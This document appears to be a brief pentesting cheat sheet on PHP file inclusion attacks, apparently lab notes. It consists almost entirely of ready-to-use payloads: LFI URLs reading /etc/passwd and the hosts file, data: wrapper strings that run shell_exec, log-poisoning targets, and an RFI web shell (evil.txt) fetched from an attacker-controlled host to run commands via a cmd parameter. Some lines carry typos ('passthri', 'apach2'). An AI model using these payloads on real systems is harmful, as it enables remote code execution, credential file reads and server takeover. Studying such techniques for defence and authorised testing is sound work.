List or read files `/etc/passwd -Linux   c:\boot.ini  -win`
```php
http://10.10.22.10/menu.php?file=c:\windows\system32\drivers\etc\hosts
```

## Local File Inclusion LFI
Read and execute files locally 

```php
http://10.11.0.22/menu.php?file=data:text/plain,<?php echo shell_exec("dir")?>

```
### PHP Wrappers
```php
data:text/plain,hello world
data:text/plain,<?php echo shell_exec("dir") ?>
```

- /var/log/auth.log  `ssh with <?php code;?>@ip or passthri(base64_decode('decode_code'))` 
- /proc/self/environ
- /var/log/apach2/access.log

## Remote FIle Inclusion RFI
Read and execute files remotely 

```python
//evil.txt 
    echo shell_exec($_GET["cmd"]);
    
http://10.11.0.22/menu.php?file=http://10.11.0.4/evil.txt?     
http://10.11.0.22/menu.php?file=http://10.11.0.4/evil.txt&cmd=ls
```

